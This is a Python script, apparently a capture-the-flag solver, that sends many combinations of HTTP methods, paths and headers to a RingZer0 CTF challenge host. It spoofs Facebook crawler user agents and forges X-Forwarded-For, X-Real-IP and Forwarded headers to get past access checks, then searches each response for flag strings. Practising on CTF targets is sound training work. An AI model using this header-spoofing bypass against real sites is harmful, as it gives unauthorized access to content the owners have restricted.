#!/usr/bin/env python3
import http.client
import re
from urllib.parse import urlparse

BASE = "http://challenges.ringzer0ctf.com:10085"
METHODS = ["GET", "HEAD", "OPTIONS", "TRACE"]
HEADER_SETS = [
    {},
    {"User-Agent": "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)"},
    {"User-Agent": "Facebot"},
    {"X-Forwarded-For": "31.13.115.1"},
    {"X-Real-IP": "31.13.115.1"},
    {"Forwarded": "for=31.13.115.1"},
]
PATHS = ["/", "/index.php", "/api.php", "/api.php?xml"]


def request(method, path, headers):
    p = urlparse(BASE)
    c = http.client.HTTPConnection(p.hostname, p.port, timeout=8)
    c.request(method, path, headers=headers)
    r = c.getresponse()
    body = r.read().decode("utf-8", "replace")
    hs = dict(r.getheaders())
    c.close()
    return r.status, hs, body


def main():
    for method in METHODS:
        for path in PATHS:
            for headers in HEADER_SETS:
                status, hs, body = request(method, path, headers)
                joined = "\n".join(f"{k}: {v}" for k, v in hs.items()) + "\n" + body
                flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+", joined)
                interesting = flags or method != "GET" or headers
                if interesting:
                    print(f"=== {method} {path} headers={headers} status={status} len={len(body)} flags={flags} ===")
                    for k, v in hs.items():
                        if k.lower() in {"flag", "x-flag", "location", "allow", "content-type", "server"} or "flag" in k.lower():
                            print(f"{k}: {v}")
                    if flags:
                        print(body[:1000])


if __name__ == "__main__":
    main()
